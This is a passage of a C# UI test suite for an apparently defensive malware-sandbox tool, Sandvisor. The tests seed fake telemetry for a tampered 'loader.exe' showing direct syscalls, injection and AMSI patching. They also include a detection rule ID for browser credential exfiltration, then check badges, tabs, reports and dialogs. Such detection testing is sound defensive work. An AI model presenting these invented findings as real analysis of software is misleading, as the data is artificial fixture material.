            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // 2. Live language switch (zh-CN -> en-US) MUST trigger re-fetching GetDetectionAnalysis with en-US
            //    and MUST NOT reset active ReportCooldownSeconds or clobber IsGeneratingReport!
            viewModel.Inspector.ReportCooldownSeconds = 19;
            viewModel.Inspector.IsGeneratingReport = true;
            int analysisReqCountBefore = backend.SentRequests.Count(r => r.Command == IpcCommands.GetDetectionAnalysis);
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            await WaitUntilAsync(
                () => backend.SentRequests.Count(r => r.Command == IpcCommands.GetDetectionAnalysis) > analysisReqCountBefore,
                window);
            PumpUi(window);
            IpcRequest lastAnalysisReq = backend.SentRequests.Last(r => r.Command == IpcCommands.GetDetectionAnalysis);
            Assert.Equal("en-US", lastAnalysisReq.DetectionAnalysis?.LanguageCode);
            Assert.Equal(19, viewModel.Inspector.ReportCooldownSeconds);
            Assert.True(viewModel.Inspector.IsGeneratingReport);
            viewModel.Inspector.IsGeneratingReport = false;
            viewModel.Inspector.ReportCooldownSeconds = 0;

            // Verify InspectorAnalysisDriverRow prefers localized MatchedFinding.Title over raw Driver.Title
            var driverRow = new InspectorAnalysisDriverRow(
                new DetectionSliceDriverDto("SV.Chain.Stealer.EtwBrowserCredExfil", AstaRuleLayer.Specific, TelemetrySignalSeverity.Critical, 40.0, "Raw English"),
                dualContextFindingZh);
            Assert.Equal(dualContextFindingZh.Title, driverRow.Title);

            // 3. Settings -> Rule Packs Modal (6 packs) + async lazy GETRULEPACKPREVIEW in Light & Dark!
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);
            viewModel.Settings.OpenRulePacksModalCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.IsRulePacksModalOpen && viewModel.RulePacksModal.RulePacks.Count == 6, window);
            PumpUi(window);

            Assert.True(viewModel.IsRulePacksModalOpen);
            Assert.Equal(6, viewModel.RulePacksModal.RulePacks.Count);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v4-rule-packs-modal-light.png");

            // Inspect Kill Chains pack -> lazily calls GETRULEPACKPREVIEW!
            RulePackRowViewModel killChainsRow = viewModel.RulePacksModal.RulePacks.Single(static p => p.PackId == "kill-chains");
            await viewModel.RulePacksModal.InspectRulePackCommand.ExecuteAsync(killChainsRow);
            PumpUi(window);
            Assert.True(viewModel.RulePacksModal.IsInspectingRulePack);
            Assert.Contains("kill-chains", viewModel.RulePacksModal.InspectingPreviewJson, StringComparison.Ordinal);
            Assert.Contains(backend.SentRequests, r => r.Command == IpcCommands.GetRulePackPreview && r.RulePackPreview?.PackId == "kill-chains");
            CaptureIfRequested(window, screenshotDir, "v4-rule-pack-preview-light.png");

            // Back to 6-pack list in Dark theme
            viewModel.RulePacksModal.CloseRulePackInspectorCommand.Execute(null);
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v4-rule-packs-modal-dark.png");
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task ProposalCAndOptionBInspectorStaticProfilesFlattenedNavAndEndAnalysisFlowAsync()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddMinutes(-2);
        const string SandboxId = ReviewSandboxId;
        SandvisorStateDocument seed = CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());

        var edgeProfile = new TelemetryStaticProfileDto(
            SignatureTrustTier: "MicrosoftApp",
            SignatureValid: true,
            VerifiedPublisherOrg: "Microsoft Corporation",
            SignatureAnomalies: 0u,
            FormatKind: "PeNative",
            Architecture: "x64",
            FileSizeBytes: 3_420_000,
            MaxEntropy: 6.18,
            ImportCount: 184,
            ExportCount: 12,
            PackerOrRuntimeTag: "MSVC",
            Capabilities:
            [
                new("cap.http", "communication/http", "Send HTTP/HTTPS requests", ["T1071.001"]),
            ],
            Sha256: "11223344556677889900aabbccddeeff11223344556677889900aabbccddeeff",
            SourceKind: 3);

        var magpieProfile = new TelemetryStaticProfileDto(
            SignatureTrustTier: "Unsigned",
            SignatureValid: false,
            VerifiedPublisherOrg: null,
            SignatureAnomalies: 0u,
            InstallerMarker: "Go",
            FormatKind: "PeGo",
            Architecture: "x64",
            FileSizeBytes: 5_180_000,
            MaxEntropy: 6.42,
            ImportCount: 68,
            ExportCount: 0,
            PackerOrRuntimeTag: "Go 1.24",
            Capabilities:
            [
                new("cap.gui", "host-interaction/gui", "Capture desktop frame for scaling", []),
            ],
            SourceKind: 3);

        var loaderProfile = new TelemetryStaticProfileDto(
            SignatureTrustTier: "Tampered",
            SignatureValid: false,
            VerifiedPublisherOrg: null,
            SignatureAnomalies: (uint)HostAuthenticodeAnomalies.ToctouMismatch, // Live header != disk header -> Memory tampered
            FormatKind: "PeNative",
            Architecture: "x64",
            FileSizeBytes: 428_032,
            MaxEntropy: 7.64,
            ImportCount: 14,
            ExportCount: 0,
            PackerOrRuntimeTag: "UPX / Custom stub",
            StructuralFlags: (uint)(Sandvisor.Core.StaticAnalysis.StaticStructuralAnomalies.PackedHighEntropy
                | Sandvisor.Core.StaticAnalysis.StaticStructuralAnomalies.RwxSection
                | Sandvisor.Core.StaticAnalysis.StaticStructuralAnomalies.Tier2DirectSyscall),
            Capabilities:
            [
                new("cap.syscall", "defense-evasion/syscall", "Invoke direct NT syscall stub", ["T1106"], IsHighSpecificityMalicious: true),
                new("cap.inject", "host-interaction/process/inject", "Allocate & write remote process memory", ["T1055"], IsHighSpecificityMalicious: true),
                new("cap.c2", "communication/http", "Connect over WinHTTP", ["T1071.001"]),
            ],
            AttckIds: ["T1106", "T1055", "T1071.001"],
            Sha256: "deadbeef00112233445566778899aabbdeadbeef00112233445566778899aabb",
            SourceKind: 3);

        List<TelemetryProcessRecord> procs =
        [
            new(1200, 500, "msedge.exe", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "msedge.exe", t0, IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 12001ul, StaticProfile: edgeProfile),
            new(2400, 500, "Magpie.exe", @"C:\Users\admin\Downloads\Magpie\Magpie.exe", "Magpie.exe", t0.AddSeconds(2), IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 24001ul, StaticProfile: magpieProfile),
            new(3600, 500, "loader.exe", @"C:\Samples\loader.exe", "loader.exe --stage2", t0.AddSeconds(5), IsAlive: true, IsTrackedRoot: true, ProcessStartKey: 36001ul, StaticProfile: loaderProfile),
        ];

        List<TelemetryArtifactRecord> artifacts =
        [
            new("art-dll-1", "dropped_payload.dll", @"C:\Users\admin\AppData\Local\Temp\dropped_payload.dll", "Created", 50, 50, t0.AddSeconds(8), 428_032, loaderProfile.Sha256, "loader.exe", 3600, CanExtract: true, TelemetrySource.LiveKernel, IsFromDiskScan: false, StaticProfile: loaderProfile),
        ];

        List<TelemetrySecuritySignal> rawSignals =
        [
            new(1, t0.AddSeconds(3), "AntiDebugQuery", "Evasion", TelemetrySignalSeverity.Medium, TelemetryTrustLevel.GuestReported, 40, "PEB BeingDebugged checked by runtime", null, "Magpie.exe", 2400, 24001ul, TelemetrySource.UserApiHook),
            new(2, t0.AddSeconds(6), "DirectSyscallDetected", "SyscallMonitor", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, 95, "Unbacked syscall SSN 0x18", null, "loader.exe", 3600, 36001ul, TelemetrySource.UserApiHook),
            new(3, t0.AddSeconds(7), "AmsiTampered", "Integrity", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, 95, "amsi!AmsiScanBuffer patched", null, "loader.exe", 3600, 36001ul, TelemetrySource.UserApiHook),
        ];

        backend.SetTelemetry(
            SandboxId,
            new SandboxTelemetrySnapshot(
                SandboxId: SandboxId,
                SandboxName: "ProposalC-Review-Lab",
                IsRunning: true,
                CanOfflineScan: false,
                HasOfflineScan: false,
                LastOfflineScanUtc: null,
                Processes: procs,
                Files: [],
                Registry: [],
                Network: [],
                LastSequence: 60,
                OfflineArtifacts: artifacts,
                SecuritySignals: rawSignals));

        List<DetectionFindingDto> findings =
        [
            new("f-pc-1", 1, AstaRuleLayer.Specific, "SV.Chain.Inject.VehBpThenInjectOrBypass", "VehBpInject", "g-loader", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.GuestReported, "配置 VEH 硬件断点后实施注入或绕过", "检测到设置硬件调试寄存器后篡改 AMSI", ["T1055", "T1562.001"], 2, t0.AddSeconds(6), t0.AddSeconds(7), "loader.exe", 3600, IsStrong: true, EvidenceSummaries: ["NtSetContextThread(hwbp_dr_set, targetPid=3600)", "AmsiTampered(amsi!AmsiScanBuffer patched)"], GroupTitle: "VEH 硬件断点注入", BenignContext: "常规软件不会在设置线程硬件断点后篡改安全监测接口。", MaliciousContext: "常见于恶意加载器结合 VEH 硬件断点绕过 AMSI/ETW 并注入载荷。", PackId: "kill-chains"),
            new("f-pc-2", 1, AstaRuleLayer.ApiHook, "SV.Hook.Evasion.DirectSyscall", "DirectSyscall", "g-loader", TelemetrySignalSeverity.High, TelemetryTrustLevel.GuestReported, "直接系统调用绕过监控", "未映射内存发起直接系统调用", ["T1106"], 1, t0.AddSeconds(6), t0.AddSeconds(6), "loader.exe", 3600, IsStrong: true, EvidenceSummaries: ["DirectSyscall(ssn=0x18, caller=<unbacked>)"], GroupTitle: "直接系统调用", PackId: "api-hooks"),
            new("f-pc-3", 1, AstaRuleLayer.Specific, "HostSignature.ToctouMismatch", "HostSignature.Toctou", "g-loader", TelemetrySignalSeverity.Critical, TelemetryTrustLevel.HostVerified, "内存映像头与磁盘不一致", "进程启动后内存 PE 头与主机校验不一致", ["T1553.002"], 1, t0.AddSeconds(5), t0.AddSeconds(5), "loader.exe", 3600, IsStrong: true, EvidenceSummaries: ["LiveHeaderState=ToctouMismatch"], GroupTitle: "内存映像篡改", PackId: "host-integrity"),
        ];

        backend.SetDetectionAnalysis(
            SandboxId,
            new DetectionAnalysisResponse(
                SandboxId: SandboxId,
                BootSeq: 1,
                AnalysisRevision: 3,
                HasData: true,
                IsLegacyUnscored: false,
                CurrentSafetyScore: 16,
                LowestSafetyScore: 16,
                LowestSafetyScoreElapsedSec: 7.0,
                Verdict: DetectionVerdict.Malicious,
                HardCeiling: 30,
                HasCoverageGap: false,
                CoverageGapReason: null,
                ActiveElapsedSec: 12.0,
                BenignRadarAxes: [new(DetectionRadarAxes.Utility, 18), new(DetectionRadarAxes.Browser, 12)],
                MaliciousRadarAxes: [new(DetectionRadarAxes.Loader, 92, true)],
                AttckHits: [new("T1055", "Defense Evasion", TelemetrySignalSeverity.Critical, 1, ["f-pc-1"]), new("T1106", "Execution", TelemetrySignalSeverity.High, 1, ["f-pc-2"])],
                Slices: [new(0, t0, t0.AddSeconds(10), 10.0, 16, -84, false, null, "Asta+Julius", [new("SV.Chain.Inject.VehBpThenInjectOrBypass", AstaRuleLayer.Specific, TelemetrySignalSeverity.Critical, 62.0, "VEH 硬件断点注入", PackId: "kill-chains")])],
                Findings: findings,
                ActiveDecisionModelName: "Built-in Offline Baseline",
                IsUsingOfflineBaseline: true));

        backend.SetDetectionReport(
            SandboxId,
            new DetectionReportResponse(
                SandboxId: SandboxId,
                ReportRevision: 1,
                HasReport: true,
                CanGenerateInterim: true,
                CooldownRemainingSeconds: 0,
                IsGenerationInProgress: false,
                LatestReport: new DetectionReportDto(
                    ReportId: 1,
                    BootSeq: 1,
                    GeneratedUtc: t0.AddSeconds(12),
                    ReportKind: DetectionReportKind.InterimSnapshot,
                    IsInterim: true,
                    IsStaleAfterOfflineScan: false,
                    ModelProfileId: null,
                    ModelDisplayName: "Built-in Deterministic",
                    IsDeterministicFallback: true,
                    FallbackReason: null,
                    FinalSafetyScore: 16,
                    LowestSafetyScore: 16,
                    Verdict: DetectionVerdict.Malicious,
                    Kpi: new DetectionReportKpiDto(16, 16, 7.0, 12.0, 3, 1, 3, 3, 2, 0, 0, false, false),
                    ExecutiveSummary: "检测到 loader.exe 存在内存映像篡改与 VEH 硬件断点注入行为，msedge.exe 与 Magpie.exe 无告警。",
                    Sections: [],
                    SummaryParagraphs: ["检测到 loader.exe 存在内存映像篡改与 VEH 硬件断点注入行为，msedge.exe 与 Magpie.exe 无告警。"],
                    CitedFindingIds: ["f-pc-1", "f-pc-2", "f-pc-3"],
                    RecommendedActions: ["隔离并复核 loader.exe 及释放的 dropped_payload.dll。"])));

        using var rail = new RecordingRailSessionController();
        var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: true, enableBackgroundPolling: false);

        try
        {
            window.Width = 1220;
            window.Height = 760;
            window.Show();
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            viewModel.NavigateInspectorCommand.Execute(null);
            viewModel.Inspector.OpenSandboxDetailCommand.Execute(
                viewModel.Inspector.Sandboxes.Single(static s => s.SandboxId == ReviewSandboxId));
            await viewModel.Inspector.RefreshTelemetryAsync();
            await WaitUntilAsync(() => viewModel.Inspector.AnalysisCurrentScore == 16, window);
            PumpUi(window);

            // Option B: verify Behavior Detections is the first active landing tab with badge count = 3 and presets ready immediately!
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            Assert.Equal(2, viewModel.Inspector.ActiveTabPresets.Count);
            Assert.Equal(3, viewModel.Inspector.DetectionBadgeCount);
            Assert.True(viewModel.Inspector.HasDetectionBadgeCount);
            Assert.True(viewModel.Inspector.ShowEndAnalysisAction);
            Assert.False(viewModel.Inspector.ShowOfflineScanAction);

            // 1. Process Tree: Trusted Microsoft badge on msedge, clean unsigned Magpie (no AntiDebugQuery noise!), tampered badge + deduped synced findings on loader.
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            InspectorProcessRow edgeRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 1200);
            Assert.True(edgeRow.HasSignatureBadge);
            Assert.True(edgeRow.IsSignatureTrusted);
            Assert.Equal("Microsoft", edgeRow.SignatureBadgeLabel);
            Assert.False(edgeRow.HasSignalBadge1);

            InspectorProcessRow magpieRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 2400);
            Assert.False(magpieRow.HasSignatureBadge);
            Assert.False(magpieRow.HasSignalBadge1);
            Assert.False(magpieRow.HasSeverityBar);

            InspectorProcessRow loaderRow = Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 3600);
            Assert.True(loaderRow.HasSignatureBadge);
            Assert.True(loaderRow.IsSignatureDanger);
            Assert.Equal("内存篡改", loaderRow.SignatureBadgeLabel);
            Assert.True(loaderRow.HasSignalBadge1);
            Assert.True(loaderRow.HasSignalBadge2);
            // HostSignature.ToctouMismatch is deduped against inline SignatureBadge, leaving 2 badges (0 overflow)!
            Assert.False(loaderRow.HasOverflowSignals);

            // Select loader.exe -> B+C Floating Sheet shows flat inline KV rows (Signature, Format, Runtime, Entropy, Imports), Anomalies, Capabilities, and unified Detections (zero raw signals section)!
            viewModel.Inspector.SelectProcessRowCommand.Execute(loaderRow);
            PumpUi(window);
            InspectorDetailViewModel loaderDetail = Assert.IsType<InspectorDetailViewModel>(viewModel.Inspector.SelectedDetail);
            Assert.Contains(loaderDetail.Metadata, f => f.Label == Loc.Instance.InspectorDetailStaticFormatLabel && f.Value == "PE64");
            InspectorDetailField entropyField = Assert.Single(loaderDetail.Metadata, f => f.Label == Loc.Instance.InspectorDetailStaticEntropyLabel);
            Assert.Equal("7.64", entropyField.Value);
            Assert.True(entropyField.IsDanger);
            Assert.Contains(loaderDetail.Metadata, f => f.Label == Loc.Instance.InspectorDetailStaticImportsLabel && f.Value == "14");
            Assert.Equal(3, loaderDetail.StaticAnomalies.Count);
            Assert.Equal(3, loaderDetail.StaticCapabilities.Count);
            Assert.Equal(3, loaderDetail.Detections.Count);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "proposal-c-processtree-drawer-light.png");

            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "proposal-c-processtree-drawer-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            // Verify "Locate in Graph" switches to Graph, highlights the node, and closes the overlay sheet so Graph stays bright & un-dimmed.
            viewModel.Inspector.LocateSelectedProcessInGraphCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsTabGraph);
            Assert.False(viewModel.Inspector.HasDetailDrawer);
            Assert.NotNull(viewModel.Inspector.SelectedGraphNodeId);

            // Return to Process Tree and verify signature badge discrimination (never renders "Mixed trust" / "混合信任").
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            // 1a. Verify HostAuthenticodeAnomalies bitmask discrimination (ToctouMismatch vs InvalidCryptographicSignature vs Revoked vs UntrustedRoot vs OversizedDigestSkipped).
            Assert.True(InspectorViewModel.TryFormatProcessSignatureBadge(
                new TelemetryStaticProfileDto("Tampered", false, null, (uint)HostAuthenticodeAnomalies.InvalidCryptographicSignature),
                out string badSigLabel, out _, out _, out bool badSigDanger, out _));
            Assert.True(badSigDanger);
            Assert.Equal("签名篡改", badSigLabel);

            Assert.True(InspectorViewModel.TryFormatProcessSignatureBadge(
                new TelemetryStaticProfileDto("Revoked", false, null, (uint)HostAuthenticodeAnomalies.RevokedCert),
                out string revLabel, out _, out _, out bool revDanger, out _));
            Assert.True(revDanger);
            Assert.Equal("证书已吊销", revLabel);

            Assert.True(InspectorViewModel.TryFormatProcessSignatureBadge(
                new TelemetryStaticProfileDto("UntrustedRoot", false, null, (uint)HostAuthenticodeAnomalies.UntrustedChain),
                out string rootLabel, out _, out _, out bool rootDanger, out bool rootWarn));
            Assert.False(rootDanger);
            Assert.True(rootWarn);
            Assert.Equal("不受信任证书", rootLabel);

            Assert.True(InspectorViewModel.TryFormatProcessSignatureBadge(
                new TelemetryStaticProfileDto("MicrosoftOs", true, "Microsoft Corporation", (uint)HostAuthenticodeAnomalies.OversizedDigestSkipped),
                out string oversizedLabel, out _, out bool oversizedTrusted, out bool oversizedDanger, out bool oversizedWarn));
            Assert.True(oversizedTrusted);
            Assert.False(oversizedDanger);
            Assert.False(oversizedWarn);
            Assert.Equal("Microsoft", oversizedLabel);

            // IsMixedTrustLineage alone without an invalid signature or other anomaly must NOT emit a Process Tree badge (never renders "混合信任").
            Assert.False(InspectorViewModel.TryFormatProcessSignatureBadge(
                new TelemetryStaticProfileDto("Unsigned", false, null, 0U, IsMixedTrustLineage: true),
                out _, out _, out _, out _, out _));

            // Verify DetectionBadgeCount counts only Medium+ findings and Driver rows format signed +/- model contributions cleanly.
            Assert.Equal(3, viewModel.Inspector.DetectionBadgeCount);
            Assert.False(viewModel.Inspector.IsDetectionBadgeWarn);
            var positiveModelDriver = new InspectorAnalysisDriverRow(
                new DetectionSliceDriverDto(
                    RuleId: "Model.Probabilities",
                    Layer: AstaRuleLayer.Generic,
                    Severity: TelemetrySignalSeverity.Info,
                    WeightDelta: +12.0,
                    Title: "benign 91% · low_risk 7% · installer 86%",
                    PackId: DetectionSliceDriverPacks.DecisionModel),
                matchedFinding: null);
            Assert.True(positiveModelDriver.IsModelDriver);
            Assert.True(positiveModelDriver.IsPositiveRescue);
            Assert.Equal("+12", positiveModelDriver.DeltaText);
            Assert.Contains("91%", positiveModelDriver.Title, StringComparison.Ordinal);

            var negativeModelDriver = new InspectorAnalysisDriverRow(
                new DetectionSliceDriverDto(
                    RuleId: "Model.Reason.1",
                    Layer: AstaRuleLayer.Generic,
                    Severity: TelemetrySignalSeverity.High,
                    WeightDelta: -18.0,
                    Title: "Unsigned loader injecting remote thread",
                    PackId: DetectionSliceDriverPacks.DecisionModel),
                matchedFinding: null);
            Assert.True(negativeModelDriver.IsHeavyDrop);
            Assert.Equal("-18", negativeModelDriver.DeltaText);

            // 2. Detections tab: flattened 38px unified findings only (zero raw signals group, pagination hidden)!
            viewModel.Inspector.SelectTabSignalsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.False(viewModel.Inspector.ShowTablePaginationBar);
            Assert.Equal(3, viewModel.Inspector.DetectionListRows.Count); // 3 unified findings only
            InspectorDetectionListRow firstFindingRow = Assert.Single(viewModel.Inspector.DetectionListRows, r => r.Finding?.FindingId == "f-pc-1");
            Assert.True(firstFindingRow.IsExpandable);

            // Verify clicking a finding row keeps IsSelected = true (no highlight wipe on OpenFindingDetail).
            viewModel.Inspector.SelectedDetectionListRow = firstFindingRow;
            PumpUi(window);
            Assert.True(firstFindingRow.IsSelected);
            Assert.Equal("finding:f-pc-1", viewModel.Inspector.SelectedDetail?.ItemKey);

            // Verify global filter preset filters primary DetectionFindingDto rows too (HostVerified leaves only f-pc-3).
            InspectorFilterPresetItem hostVerifiedPreset = Assert.Single(viewModel.Inspector.ActiveTabPresets, p => p.Key == "HostVerified");
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(hostVerifiedPreset);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Single(viewModel.Inspector.DetectionListRows, r => r.IsFindingParent);
            Assert.Equal("f-pc-3", Assert.Single(viewModel.Inspector.DetectionListRows, r => r.IsFindingParent).Finding?.FindingId);
            viewModel.Inspector.ClearActiveTabFiltersCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            firstFindingRow = Assert.Single(viewModel.Inspector.DetectionListRows, r => r.Finding?.FindingId == "f-pc-1");
            viewModel.Inspector.ToggleDetectionRowExpandCommand.Execute(firstFindingRow);
            PumpUi(window);
            Assert.Contains(viewModel.Inspector.DetectionListRows, r => r.IsFindingChildEvidence);
            CaptureIfRequested(window, screenshotDir, "proposal-c-detections-expanded-light.png");

            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "proposal-c-detections-expanded-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            // 3. Report tab: Dynamic single-line canonical Rule-Pack SegTrack (All + only active packs: kill-chains, api-hooks, host-integrity)
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            viewModel.Inspector.SelectTabReportCommand.Execute(null);
            await WaitUntilAsync(() => viewModel.Inspector.ShowReportReady, window);
            PumpUi(window);
            Assert.Equal(4, viewModel.Inspector.ReportRulePackTabs.Count); // All + kill-chains + api-hooks + host-integrity
            Assert.Equal(["all", "kill-chains", "api-hooks", "host-integrity"], viewModel.Inspector.ReportRulePackTabs.Select(static t => t.PackId).ToArray());
            CaptureIfRequested(window, screenshotDir, "proposal-c-report-packs-light.png");

            viewModel.Inspector.SelectReportRulePackCommand.Execute("host-integrity");
            PumpUi(window);
            InspectorReportFindingRow hostCard = Assert.Single(viewModel.Inspector.FilteredReportFindings);
            Assert.Equal("host-integrity", hostCard.PackId);
            Assert.Equal("主机完整性校验", hostCard.LayerLabel);

            viewModel.Inspector.SelectReportRulePackCommand.Execute("all");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "proposal-c-report-packs-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            // 4. Graph tab: synced SignalCount (0 on Magpie despite raw AntiDebugQuery, 3 on loader) + compact SubLabel <= 20 chars
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            BehaviorGraphNode magpieNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Label == "Magpie.exe");
            Assert.Equal(0, magpieNode.SignalCount);
            Assert.False(magpieNode.IsDanger);
            Assert.False(magpieNode.IsWarning);

            BehaviorGraphNode edgeNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Label == "msedge.exe");
            Assert.Equal("Microsoft (1200)", edgeNode.SubLabel);
            Assert.True(edgeNode.SubLabel!.Length <= 20);

            BehaviorGraphNode loaderNode = Assert.Single(viewModel.Inspector.GraphModel.Nodes, n => n.Label == "loader.exe");
            Assert.Equal(3, loaderNode.SignalCount);
            Assert.True(loaderNode.IsDanger);
            CaptureIfRequested(window, screenshotDir, "proposal-c-graph-light.png");

            // 5. Artifacts tab: clicking dropped_payload.dll renders inline Static KV rows + Capabilities in Artifact Floating Sheet!
            viewModel.Inspector.SelectTabArtifactsCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            InspectorArtifactRow artRow = Assert.Single(viewModel.Inspector.PagedArtifacts);
            viewModel.Inspector.SelectArtifactRowCommand.Execute(artRow);
            PumpUi(window);
            Assert.Contains(viewModel.Inspector.SelectedDetail!.Metadata, f => f.Label == Loc.Instance.InspectorDetailStaticFormatLabel);
            Assert.Equal(3, viewModel.Inspector.SelectedDetail.StaticCapabilities.Count);
            CaptureIfRequested(window, screenshotDir, "proposal-c-artifact-drawer-light.png");

            // 6. Option B Smart Narrow Overflow: at the 820px minimum window width with Detail Drawer open, trailing tabs collapse cleanly into "更多 (N) ▾"
            //    while Behavior Detections stays pinned first; when container width forces ProcessTree into overflow (visibleCount <= 5),
            //    PrimaryTabsGroupDivider hides cleanly so no dangling divider appears.
            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            Grid primaryTabsHost = inspectorView.FindControl<Grid>("PrimaryTabsBarHost")!;
            Border groupDivider = inspectorView.FindControl<Border>("PrimaryTabsGroupDivider")!;
            Button tabSignalsBtn = inspectorView.FindControl<Button>("TabSignalsButton")!;
            window.Width = window.MinWidth;
            PumpUi(window);
            inspectorView.UpdatePrimaryTabsOverflow();
            PumpUi(window);
            Assert.NotEmpty(viewModel.Inspector.OverflowTabs);
            Assert.True(tabSignalsBtn.IsVisible);
            Button overflowBtn = inspectorView.FindControl<Button>("PrimaryTabsOverflowButton")!;
            Assert.True(overflowBtn.IsVisible);
            CaptureIfRequested(window, screenshotDir, "option-b-narrow-overflow-light.png", minWidth: 800);

            primaryTabsHost.MaxWidth = 360;
            PumpUi(window);
            inspectorView.UpdatePrimaryTabsOverflow();
            PumpUi(window);
            Assert.True(tabSignalsBtn.IsVisible);
            Assert.Contains(viewModel.Inspector.OverflowTabs, t => t.Tab == InspectorTab.ProcessTree);
            Assert.False(groupDivider.IsVisible);
            primaryTabsHost.MaxWidth = double.PositiveInfinity;

            // Restore default width -> all 10 tabs visible, divider visible, overflow button hidden again.
            window.Width = 1220;
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            PumpUi(window);
            inspectorView.UpdatePrimaryTabsOverflow();
            PumpUi(window);
            Assert.Empty(viewModel.Inspector.OverflowTabs);
            Assert.True(groupDivider.IsVisible);
            Assert.False(overflowBtn.IsVisible);

            // Unselected labels must take the tab's quiet color instead of the app-wide TextBlock ink, so the selected tab stands out.
            Button tabReportBtn = inspectorView.FindControl<Button>("TabReportButton")!;
            Assert.False(viewModel.Inspector.IsTabReport);
            Assert.Equal(tabReportBtn.Foreground, FindSingleDescendant<TextBlock>(tabReportBtn).Foreground);

            // 7. Option B Contextual End Analysis Flow: Running ("结束分析") -> Modal Confirmation -> Esc cancels (before underlying Detail Drawer) -> Confirm executes EndSandboxAnalysis -> Stopped ("离线取证")!
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.True(viewModel.Inspector.ShowEndAnalysisAction);
            Assert.False(viewModel.Inspector.ShowOfflineScanAction);

            // Open a detail drawer underneath so we verify Escape dismisses the top-most End Analysis modal first.
            viewModel.Inspector.SelectProcessRowCommand.Execute(Assert.Single(viewModel.Inspector.PagedProcesses, r => r.ProcessId == 3600));
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);

            viewModel.Inspector.RequestEndAnalysisCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Inspector.IsEndAnalysisConfirmOpen);
            CaptureIfRequested(window, screenshotDir, "option-b-end-analysis-modal-light.png");

            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "option-b-end-analysis-modal-dark.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            PumpUi(window);

            // Escape closes top-most End Analysis modal without closing underlying Detail Drawer or stopping sandbox.
            window.KeyPressQwerty(PhysicalKey.Escape, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.IsEndAnalysisConfirmOpen);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(viewModel.Inspector.ShowEndAnalysisAction);
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
